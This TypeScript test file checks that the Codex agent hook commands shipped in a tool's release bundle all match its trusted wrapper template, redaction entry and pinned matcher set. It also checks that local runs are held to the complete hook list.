test('release gate: the real dist contract test actually ran', { skip: process.env.NASSAJ_TEST_RELEASE_GATE !== '1' }, () => {
  assert.equal(REAL_SKIP, false, `release gate: the dist contract test would be skipped (${REAL_SKIP})`);
});

test('T-2128 qa L1: every hook of the real nassaj-core Codex dist is nassaj\'s and trusted', { skip: REAL_SKIP }, async () => {
  const text = fs.readFileSync(REAL_DIST, 'utf8');
  // T-1801 M7: the PostToolUse redaction entry has its own form and trust test (codex-hook-trust.redact.test.ts).
  const commands: string[] = (JSON.parse(text).hooks.PreToolUse as Array<{ hooks: Array<{ command: string }> }>)
    .flatMap((group) => group.hooks.map((hook) => hook.command));
  for (const group of (JSON.parse(text).hooks.PostToolUse ?? []) as Array<{ hooks: Array<{ command: string }> }>) {
    for (const hook of group.hooks) assert.equal(hook.command, NATIVE_REDACT_ENTRIES.codex.command, 'the bundle\'s redaction entry');
  }
  assert.ok(commands.length >= 2);
  const realCore = fs.realpathSync(REAL_CORE);
  for (const command of commands) {
    const rendered = command.replaceAll('@NASSAJ_CORE@', realCore);
    assert.equal(isNassajCodexHookCommand(rendered), true, rendered);
    const [, engine, tag] = /\/hooks\/([a-z-]+)\.js; .* # (\S+)$/u.exec(rendered) ?? [];
    assert.equal(rendered, wrapper(realCore, engine, tag), 'the test template is the dist form');
  }
  const policy = JSON.parse(fs.readFileSync(path.join(REAL_CORE, 'policy', 'service-gate.json'), 'utf8'));
  assert.deepEqual(policy.deploy.envPassthrough, PASSTHROUGH, 'lockstep with deploy.envPassthrough');
  const groups = JSON.parse(text).hooks.PreToolUse as Array<{ matcher: string; hooks: Array<{ command: string }> }>;
  const real = Object.fromEntries(groups.map((group) => [/\/hooks\/([a-z-]+)\.js; /u.exec(group.hooks[0].command)?.[1], group.matcher]));
  // A node's core may lag (fleet lag): the full pinned set is required only of a release.
  if (process.env.NASSAJ_TEST_RELEASE_GATE === '1') assert.deepEqual(real, NASSAJ_CODEX_HOOK_MATCHERS, 'release: the full pinned set');
  const asInstalled = (command: string) => real[/\/hooks\/([a-z-]+)\.js; /u.exec(command)?.[1] ?? ''] ?? 'Bash';
  const codexHome = home(commands.map((command) => command.replaceAll('@NASSAJ_CORE@', realCore)), MEMBER, asInstalled);
  const post = JSON.parse(text.replaceAll('@NASSAJ_CORE@', realCore)).hooks.PostToolUse;
  if (post) {
    const installed = JSON.parse(fs.readFileSync(path.join(codexHome, 'hooks.json'), 'utf8'));
    fs.writeFileSync(path.join(codexHome, 'hooks.json'), JSON.stringify({ hooks: { ...installed.hooks, PostToolUse: post } }));
  }
  assert.equal((await ensure(codexHome, fakeCli(codexHome), realCore)).length, commands.length + (post?.length ?? 0));
});

test('T-2128 qa M5: a local run\'s hook list is held to the same complete set from the server\'s core', async () => {
  const read = (codexHome: string) => readCompleteCodexHookTrust({
    codexBin: '/bin/codex', codexHome, cwd: codexHome, spawnImpl: fakeCli(codexHome).spawnImpl, coreRoot: CORE,
  });
  const gateOnly = home([DIST.gate]);
  await assert.rejects(read(gateOnly), (error: { code?: string; message: string }) => (
    error.code === CODEX_HOOK_TRUST_CODE && error.message.includes('live-root-guard')));
  assert.equal((await read(home([...ALL, 'echo member-own']))).length, ALL.length + 1, 'member hooks still listed');
  assert.equal((await read(home(['echo member-own']))).length, 1, 'no nassaj hook: nothing to complete');
});
